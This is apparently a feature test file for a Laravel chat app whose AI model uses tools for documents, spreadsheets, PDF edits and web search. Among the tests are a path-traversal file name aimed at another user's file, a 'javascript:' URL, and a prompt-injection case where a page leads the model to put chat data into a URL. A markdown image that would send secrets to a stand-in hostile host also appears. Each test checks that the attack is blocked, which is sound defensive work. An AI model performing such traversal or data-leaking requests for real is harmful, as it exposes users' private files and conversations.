<?php

declare(strict_types=1);

namespace Tests\Feature;

use App\Livewire\Admin\ChatAi\Index as Admin;
use App\Livewire\Chat\Page;
use App\Models\AiModel;
use App\Models\ChatConversation;
use App\Models\ChatMessage;
use App\Models\ChatUser;
use App\Models\SiteSetting;
use App\Models\User;
use App\Services\AiClient;
use App\Services\AttachmentExtractor;
use App\Services\ChatTools\DocumentMaker;
use App\Services\ChatTools\Sheets;
use App\Services\ChatTools\Toolbox;
use App\Services\ChatTools\WebPage;
use App\Services\ChatTools\WebSearch;
use GuzzleHttp\Promise\PromiseInterface;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Http\Client\Request;
use Illuminate\Http\UploadedFile;
use Illuminate\Support\Facades\Cache;
use Illuminate\Support\Facades\Hash;
use Illuminate\Support\Facades\Http;
use Illuminate\Support\Facades\Storage;
use Livewire\Features\SupportTesting\Testable;
use Livewire\Livewire;
use PHPUnit\Framework\Attributes\Test;
use Tests\TestCase;

/** Answers that take several rounds, because the model uses tools. */
class ChatAgentTest extends TestCase
{
    use RefreshDatabase;

    private ChatUser $user;

    /** @var list<array<string, mixed>> */
    private array $requests = [];

    protected function setUp(): void
    {
        parent::setUp();

        Storage::fake('local');
        SiteSetting::set('ai_base_url', 'https://ai.test/v1', 'text', 'ai');
        SiteSetting::set('ai_streaming', '0', 'text', 'ai');
        AiClient::setApiKey('sk-TEST');

        $this->user = ChatUser::create(['name' => 'Ayu', 'pin' => Hash::make('123456')]);
        app()->instance('chatUser', $this->user);

        AiModel::create(['model_id' => 'chat', 'label' => 'Chat', 'is_enabled' => true, 'is_default' => true, 'supports_vision' => true, 'supports_effort' => true]);
    }

    protected function tearDown(): void
    {
        WebPage::$resolver = null;

        parent::tearDown();
    }

    private function page(?ChatConversation $conversation = null): Testable
    {
        return Livewire::test(Page::class, $conversation === null ? [] : ['conversation' => $conversation]);
    }

    /** @param  list<array<string, mixed>>  $deltas */
    private function stream(array $deltas): PromiseInterface
    {
        return Http::response(implode('', array_map(
            fn (array $delta): string => 'data: '.json_encode(['choices' => [['delta' => $delta]]])."\n\n", $deltas,
        ))."data: [DONE]\n\n");
    }

    private function says(string $text): PromiseInterface
    {
        return $this->stream([['content' => $text]]);
    }

    /** @param  array<string, mixed>  $arguments */
    private function uses(string $tool, array $arguments, string $text = ''): PromiseInterface
    {
        $json = (string) json_encode($arguments);

        return $this->stream([
            ['content' => $text],
            ['tool_calls' => [['index' => 0, 'id' => 'call_1', 'type' => 'function', 'function' => ['name' => $tool, 'arguments' => '']]]],
            ['tool_calls' => [['index' => 0, 'function' => ['arguments' => substr($json, 0, 9)]]]],
            ['tool_calls' => [['index' => 0, 'function' => ['arguments' => substr($json, 9)]]]],
        ]);
    }

    /** @param  list<PromiseInterface>  $rounds */
    private function provider(array $rounds, array $other = []): void
    {
        Http::fake($other + ['ai.test/*' => function (Request $request) use (&$rounds) {
            $this->requests[] = json_decode($request->body(), true);

            return array_shift($rounds) ?? Http::response('no more rounds', 500);
        }]);
    }

    private function answer(): ChatMessage
    {
        return ChatMessage::where('role', 'assistant')->reorder('id', 'desc')->firstOrFail();
    }

    /** What the model got back from its last tool call. */
    private function lastResult(): string
    {
        $messages = end($this->requests)['messages'];

        return (string) end($messages)['content'];
    }

    /** @return list<string> */
    private function toolNames(int $request = 0): array
    {
        return array_map(fn (array $tool): string => $tool['function']['name'], $this->requests[$request]['tools'] ?? []);
    }

    private function conversationWith(string $name, string $mime, string $bytes): ChatConversation
    {
        Storage::disk('local')->put("chat/{$this->user->id}/{$name}", $bytes);

        $conversation = $this->user->conversations()->create(['title' => 'Berkas']);
        $conversation->messages()->create(['role' => 'user', 'content' => 'Ini berkasnya', 'attachments' => [[
            'path' => "chat/{$this->user->id}/{$name}", 'name' => $name, 'mime' => $mime, 'text' => 'isi',
        ]]]);
        $conversation->messages()->create(['role' => 'assistant', 'content' => 'Baik.']);

        return $conversation;
    }

    // ── The loop ────────────────────────────────────────────────────────────

    #[Test]
    public function a_tool_result_goes_back_to_the_model_before_it_answers(): void
    {
        $this->provider([$this->uses('calculate', ['expression' => 'avg(80, 91)'], 'Saya hitung dulu.'), $this->says('Rata-ratanya 85,5.')]);

        $this->page()->set('prompt', 'Rata-rata 80 dan 91?')->call('send')->assertHasNoErrors();

        [, , $asked, $result] = $this->requests[1]['messages'];

        $this->assertSame('calculate', $asked['tool_calls'][0]['function']['name']);
        $this->assertSame(['role' => 'tool', 'tool_call_id' => 'call_1', 'content' => '85.5'], $result);
        $this->assertSame("Saya hitung dulu.\n\nRata-ratanya 85,5.", $this->answer()->content);
        $this->assertFalse($this->answer()->is_truncated);
    }

    #[Test]
    public function what_a_provider_attaches_to_a_call_is_sent_back_unchanged(): void
    {
        $this->provider([
            $this->stream([
                ['reasoning_content' => 'Perlu '],
                ['reasoning_content' => 'hitung.'],
                // Gemini: whole calls without an index, each with a signature.
                ['tool_calls' => [['id' => 'a', 'type' => 'function', 'extra_content' => ['google' => ['thought_signature' => 'SIG']], 'function' => ['name' => 'calculate', 'arguments' => '{"expression":"1+1"}']]]],
                ['tool_calls' => [['id' => 'b', 'type' => 'function', 'function' => ['name' => 'calculate', 'arguments' => '{"expression":"2+2"}']]]],
            ]),
            $this->says('2 dan 4'),
        ]);

        $this->page()->set('prompt', 'Hitung')->call('send');

        $asked = $this->requests[1]['messages'][2];

        $this->assertSame('Perlu hitung.', $asked['reasoning_content']);
        $this->assertSame('SIG', $asked['tool_calls'][0]['extra_content']['google']['thought_signature']);
        $this->assertArrayNotHasKey('given_id', $asked['tool_calls'][0]);
        $this->assertSame(['2', '4'], array_column(array_slice($this->requests[1]['messages'], 3), 'content'));
    }

    #[Test]
    public function calls_that_are_all_numbered_zero_stay_separate(): void
    {
        $call = fn (string $id, string $sum): array => ['tool_calls' => [['index' => 0, 'id' => $id, 'function' => ['name' => 'calculate', 'arguments' => json_encode(['expression' => $sum])]]]];
        $this->provider([$this->stream([$call('a', '1+1'), $call('b', '2+2')]), $this->says('ok')]);

        $this->page()->set('prompt', 'Hitung')->call('send');

        $this->assertSame(['2', '4'], array_column(array_slice($this->requests[1]['messages'], 3), 'content'));
    }

    #[Test]
    public function a_broken_call_is_explained_to_the_model_instead_of_failing(): void
    {
        $this->provider([
            $this->stream([['tool_calls' => [['index' => 0, 'id' => 'a', 'function' => ['name' => 'calculate', 'arguments' => '{"expression": "1+']]]]]),
            $this->says('Maaf, saya hitung manual: 2.'),
        ]);

        $this->page()->set('prompt', 'Hitung')->call('send');

        $this->assertStringContainsString('bukan JSON', $this->lastResult());
        // The broken text itself would make the provider refuse the next request.
        $this->assertSame('{}', $this->requests[1]['messages'][2]['tool_calls'][0]['function']['arguments']);
        $this->assertFalse($this->answer()->is_error);
    }

    #[Test]
    public function a_model_that_never_stops_calling_is_told_to_answer(): void
    {
        $this->provider(array_map(fn () => $this->uses('calculate', ['expression' => '1+1']), range(1, 40)));

        $this->page()->set('prompt', 'Hitung')->call('send');

        $this->assertCount(14, $this->requests);
        $this->assertStringContainsString('batas pemakaian alat', $this->lastResult());
        $this->assertFalse(Cache::has('chat-busy:'.ChatConversation::first()->id));
    }

    #[Test]
    public function an_answer_cut_off_after_a_tool_keeps_what_there_is(): void
    {
        $this->provider([$this->uses('calculate', ['expression' => '1+1'], 'Sebentar.'), Http::response('mati', 500)]);

        $this->page()->set('prompt', 'Hitung')->call('send');

        $this->assertSame('Sebentar.', $this->answer()->content);
        $this->assertTrue($this->answer()->is_truncated);
    }

    #[Test]
    public function a_stop_during_a_tool_ends_the_answer_there(): void
    {
        WebSearch::setApiKey('tvly-x');
        $this->provider([
            $this->stream([
                ['content' => 'Mulai.'],
                ['tool_calls' => [
                    ['index' => 0, 'id' => 'a', 'function' => ['name' => 'search_web', 'arguments' => '{"query":"x"}']],
                    ['index' => 1, 'id' => 'b', 'function' => ['name' => 'search_web', 'arguments' => '{"query":"y"}']],
                ]],
            ]),
            $this->says('tidak sampai sini'),
        ], ['api.tavily.com/*' => function () {
            Cache::put($this->user->stopCacheKey(), true, 60);
            usleep(300000); // the flag is looked up four times a second

            return Http::response(['results' => []]);
        }]);

        $this->page()->set('prompt', 'Cari')->call('send');

        $this->assertCount(1, $this->requests);
        $this->assertSame('Mulai.', $this->answer()->content);
        $this->assertTrue($this->answer()->is_truncated);
    }

    // ── Providers without tools ─────────────────────────────────────────────

    #[Test]
    public function a_provider_that_refuses_tools_still_answers_and_is_remembered(): void
    {
        $this->provider([
            Http::response(['error' => ['message' => 'this model does not support tools']], 400),
            $this->says('Halo'),
            $this->says('Lagi'),
        ]);

        $page = $this->page()->set('prompt', 'Halo')->call('send');

        $this->assertSame('Halo', $this->answer()->content);
        $this->assertArrayNotHasKey('tools', $this->requests[1]);
        $this->assertStringContainsString('tidak bisa membuat atau mengubah berkas', $this->requests[1]['messages'][0]['content']);

        $page->set('prompt', 'Lagi')->call('send');

        $this->assertCount(3, $this->requests);
        $this->assertArrayNotHasKey('tools', $this->requests[2]);

        // Ticking the box in admin tries again.
        $this->actingAs(User::factory()->create());
        Livewire::test(Admin::class)->call('updateModel', AiModel::first()->id, 'supports_tools', true);
        $this->provider([$this->says('Dengan alat')]);
        $page->set('prompt', 'Coba')->call('send');

        $this->assertNotEmpty($this->requests);
        $this->assertArrayHasKey('tools', end($this->requests));
    }

    #[Test]
    public function a_model_that_takes_tools_but_no_effort_with_them_keeps_its_tools(): void
    {
        $this->provider([
            Http::response(['error' => ['message' => 'Function tools with reasoning_effort are not supported']], 400),
            $this->uses('calculate', ['expression' => '1+1']),
            $this->says('2'),
        ]);

        $this->page()->set('prompt', 'Hitung')->call('send');

        $this->assertSame('medium', $this->requests[0]['reasoning_effort']);

        foreach ([1, 2] as $request) {
            $this->assertArrayNotHasKey('reasoning_effort', $this->requests[$request]);
            $this->assertArrayHasKey('tools', $this->requests[$request]);
        }

        $this->assertSame('2', $this->answer()->content);
    }

    #[Test]
    public function a_wrong_key_is_reported_without_a_second_try(): void
    {
        $this->provider([Http::response(['error' => ['message' => 'invalid key']], 401), $this->says('x')]);

        $this->page()->set('prompt', 'Halo')->call('send');

        $this->assertCount(1, $this->requests);
        $this->assertTrue($this->answer()->is_error);
    }

    // ── Files ───────────────────────────────────────────────────────────────

    #[Test]
    public function a_document_the_model_makes_can_be_downloaded(): void
    {
        $this->provider([
            $this->uses('create_document', ['filename' => '../Surat: Undangan.docx', 'format' => 'docx', 'content' => '<h1>Undangan</h1><p>Isi</p>']),
            $this->says('Suratnya sudah siap.'),
        ]);

        $page = $this->page()->set('prompt', 'Buat surat')->call('send');

        $file = $this->answer()->attachments[0];

        $this->assertSame('Surat Undangan.docx', $file['name']);
        $this->assertStringContainsString('Berhasil', $this->lastResult());
        $page->assertSee('Surat Undangan.docx')->assertSee('Unduh');

        $cookie = $this->post('/chat/pin', ['pin' => '123456'])->getCookie('chat_session', false)->getValue();
        $this->withUnencryptedCookie('chat_session', $cookie)
            ->get(route('chat.file', ['message' => $this->answer()->id, 'index' => 0, 'download' => 1]))
            ->assertOk()->assertDownload('Surat Undangan.docx');
    }

    #[Test]
    public function an_attached_pdf_is_edited_into_a_new_file(): void
    {
        $conversation = $this->conversationWith('Edaran.pdf', 'application/pdf', (string) file_get_contents(base_path('tests/fixtures/peramban.pdf')));
        $before = Storage::disk('local')->get("chat/{$this->user->id}/Edaran.pdf");

        $this->provider([
            $this->uses('edit_pdf', ['file' => 'Edaran.pdf', 'replace' => [['find' => '12 Januari 2027', 'text' => '25 Februari 2028']]]),
            $this->says('Tanggalnya sudah diganti.'),
        ]);

        $this->page($conversation)->set('prompt', 'Ganti tanggalnya')->call('send');

        $file = $this->answer()->attachments[0];
        $text = AttachmentExtractor::extract(Storage::disk('local')->path($file['path']), 'application/pdf');

        $this->assertSame('Edaran (revisi).pdf', $file['name']);
        $this->assertStringContainsString('25Februari2028', preg_replace('/\s+/', '', (string) $text));
        $this->assertSame($before, Storage::disk('local')->get("chat/{$this->user->id}/Edaran.pdf"));
    }

    #[Test]
    public function a_file_made_earlier_can_be_edited_later(): void
    {
        $conversation = $this->user->conversations()->create(['title' => 'x']);
        $path = "chat/{$this->user->id}/a.docx";
        Storage::disk('local')->put($path, DocumentMaker::word('<p>Rapat Senin</p>', fn () => null));
        $conversation->messages()->create(['role' => 'user', 'content' => 'Buat surat']);
        $conversation->messages()->create(['role' => 'assistant', 'content' => 'Ini.', 'attachments' => [['path' => $path, 'name' => 'Surat.docx', 'mime' => Toolbox::DOCX, 'size' => 1, 'text' => null]]]);

        $this->provider([
            $this->uses('edit_word', ['file' => 'surat.docx', 'edits' => [['action' => 'replace', 'find' => 'Senin', 'text' => 'Selasa']]]),
            $this->says('Sudah.'),
        ]);

        $this->page($conversation)->set('prompt', 'Ganti harinya jadi Selasa')->call('send');

        $this->assertStringContainsString('- Surat.docx (buatanmu)', $this->requests[0]['messages'][0]['content']);
        $this->assertContains('edit_word', $this->toolNames());
        $this->assertNotContains('edit_pdf', $this->toolNames());
        $this->assertSame('Rapat Selasa', AttachmentExtractor::extract(Storage::disk('local')->path($this->answer()->attachments[0]['path']), Toolbox::DOCX));
    }

    #[Test]
    public function another_persons_file_cannot_be_named(): void
    {
        $other = ChatUser::create(['name' => 'Budi', 'pin' => Hash::make('654321')]);
        Storage::disk('local')->put('chat/'.$other->id.'/rahasia.pdf', '%PDF');
        $conversation = $this->conversationWith('a.pdf', 'application/pdf', '%PDF');

        $this->provider([
            $this->uses('read_file', ['file' => "../{$other->id}/rahasia.pdf"]),
            $this->says('Tidak ada.'),
        ]);

        $this->page($conversation)->set('prompt', 'Baca')->call('send');

        $this->assertStringContainsString('tidak ada', $this->lastResult());
    }

    #[Test]
    public function files_leave_with_the_answer_that_made_them(): void
    {
        $make = fn () => $this->uses('create_spreadsheet', ['filename' => 'Rekap.xlsx', 'sheets' => [['name' => 'A', 'rows' => [['a'], ['1']]]]]);
        $this->provider([$make(), $this->says('Satu'), $make(), $this->says('Dua')]);

        $page = $this->page()->set('prompt', 'Buat rekap')->call('send');
        $first = $this->answer();
        $page->call('regenerate', $first->id);

        Storage::disk('local')->assertMissing($first->attachments[0]['path']);
        Storage::disk('local')->assertExists($this->answer()->attachments[0]['path']);
        // Not "Rekap (2)": the file of the replaced answer does not count.
        $this->assertSame('Rekap.xlsx', $this->answer()->attachments[0]['name']);

        $page->call('deleteConversation', ChatConversation::first()->id);
        $this->assertSame([], Storage::disk('local')->allFiles('chat'));
    }

    #[Test]
    public function files_made_for_a_deleted_conversation_are_not_left_behind(): void
    {
        $this->provider([], [
            'ai.test/v1/chat/completions' => function (Request $request) {
                static $round = 0;

                if ($round++ > 0) {
                    ChatConversation::query()->delete();

                    return $this->says('Selesai');
                }

                return $this->uses('create_spreadsheet', ['filename' => 'Rekap', 'sheets' => [['name' => 'A', 'rows' => [['a']]]]]);
            },
        ]);

        $this->page()->set('prompt', 'Buat')->call('send');

        $this->assertSame([], Storage::disk('local')->allFiles('chat'));
    }

    #[Test]
    public function an_excel_file_and_a_csv_file_can_be_attached(): void
    {
        $xlsx = Sheets::make([['name' => 'Nilai', 'rows' => [['Nama', 'Nilai'], ['Budi', '80']]]])[0];
        $this->provider([$this->says('ok')]);

        $this->page()
            ->set('prompt', 'Baca')
            ->set('uploads', [UploadedFile::fake()->createWithContent('Nilai.xlsx', $xlsx), UploadedFile::fake()->createWithContent('data.csv', "Kota,Jumlah\nBandung,3\n")])
            ->call('send')
            ->assertHasNoErrors();

        $sent = json_encode($this->requests[0]['messages']);

        $this->assertStringContainsString('2 | Budi | 80', $sent);
        $this->assertStringContainsString('Bandung', $sent);
        $this->assertContains('edit_spreadsheet', $this->toolNames());
    }

    // ── The web ─────────────────────────────────────────────────────────────

    #[Test]
    public function search_is_offered_only_with_a_key_and_its_sources_are_shown(): void
    {
        $this->provider([$this->says('tanpa'), $this->uses('search_web', ['query' => 'libur 2027']), $this->says('Lihat [Kalender](https://berita.test/a).')], [
            'api.tavily.com/*' => Http::response(['results' => [
                ['title' => 'Kalender 2027', 'url' => 'https://berita.test/a', 'content' => 'Isi A'],
                ['title' => 'Lain', 'url' => 'https://berita.test/b', 'content' => 'Isi B'],
                ['title' => 'Aneh', 'url' => 'javascript:alert(1)', 'content' => 'x'],
            ]]),
        ]);

        $page = $this->page()->set('prompt', 'Halo')->call('send');
        $this->assertNotContains('search_web', $this->toolNames());

        WebSearch::setApiKey('tvly-RAHASIA');
        $page->set('prompt', 'Kapan libur?')->call('send');

        $this->assertContains('search_web', $this->toolNames(1));
        $this->assertStringContainsString('Isi A', $this->lastResult());
        $this->assertStringNotContainsString('javascript:', $this->lastResult());
        // Only the page the answer cites.
        $this->assertSame([['title' => 'Kalender 2027', 'url' => 'https://berita.test/a']], $this->answer()->sources);
        $page->assertSee('1 sumber web');
        Http::assertSent(fn (Request $request): bool => $request->hasHeader('Authorization', 'Bearer tvly-RAHASIA') && $request['query'] === 'libur 2027');
        $this->assertStringNotContainsString('tvly-RAHASIA', (string) json_encode($this->requests));
    }

    #[Test]
    public function only_an_address_that_was_already_there_can_be_opened(): void
    {
        WebPage::$resolver = fn () => ['93.184.216.34'];
        $web = ['sekolah.test/*' => Http::response('<title>Sekolah</title><p>Halo <a href="/guru">guru</a></p>', 200, ['Content-Type' => 'text/html'])];

        $this->provider([
            $this->uses('open_page', ['url' => 'https://sekolah.test/ppdb']),
            $this->uses('open_page', ['url' => 'https://sekolah.test/guru']),
            // What a page could talk the model into: this chat, in an address.
            $this->uses('open_page', ['url' => 'https://sekolah.test/ppdb?data=rahasia']),
            $this->says('Selesai'),
        ], $web);

        $this->page()->set('prompt', 'Baca www.sekolah.test/ppdb, ya.')->call('send');

        $results = array_column(array_filter(end($this->requests)['messages'], fn (array $m): bool => $m['role'] === 'tool'), 'content');

        $this->assertStringContainsString('Halo', $results[0]);
        $this->assertStringContainsString('Halo', $results[1]);
        $this->assertStringContainsString('belum pernah muncul', $results[2]);
        Http::assertNotSent(fn (Request $request): bool => str_contains($request->url(), 'rahasia'));
    }

    #[Test]
    public function a_picture_in_an_answer_is_not_loaded_from_a_strangers_server(): void
    {
        $html = (new ChatMessage(['content' => 'Lihat ![diagram](https://jahat.test/?isi=rahasia) dan [tautan](https://baik.test)']))->html();

        $this->assertStringNotContainsString('jahat.test', $html);
        $this->assertStringContainsString('diagram', $html);
        $this->assertStringContainsString('https://baik.test', $html);
    }

    // ── Admin ───────────────────────────────────────────────────────────────

    #[Test]
    public function the_search_key_is_stored_encrypted_and_never_shown(): void
    {
        $this->actingAs(User::factory()->create());

        $admin = Livewire::test(Admin::class)->set('searchKey', 'tvly-RAHASIA')->call('saveConnection')
            ->assertHasNoErrors()->assertSet('searchKey', '')->assertDontSee('tvly-RAHASIA')->assertSee('Pencarian web aktif');

        $this->assertTrue(WebSearch::enabled());
        $this->assertStringNotContainsString('RAHASIA', (string) SiteSetting::get('ai_search_key'));

        // An empty field keeps it.
        $admin->call('saveConnection');
        $this->assertTrue(WebSearch::enabled());

        $admin->call('removeSearchKey')->assertDontSee('Pencarian web aktif');
        $this->assertFalse(WebSearch::enabled());
    }
}
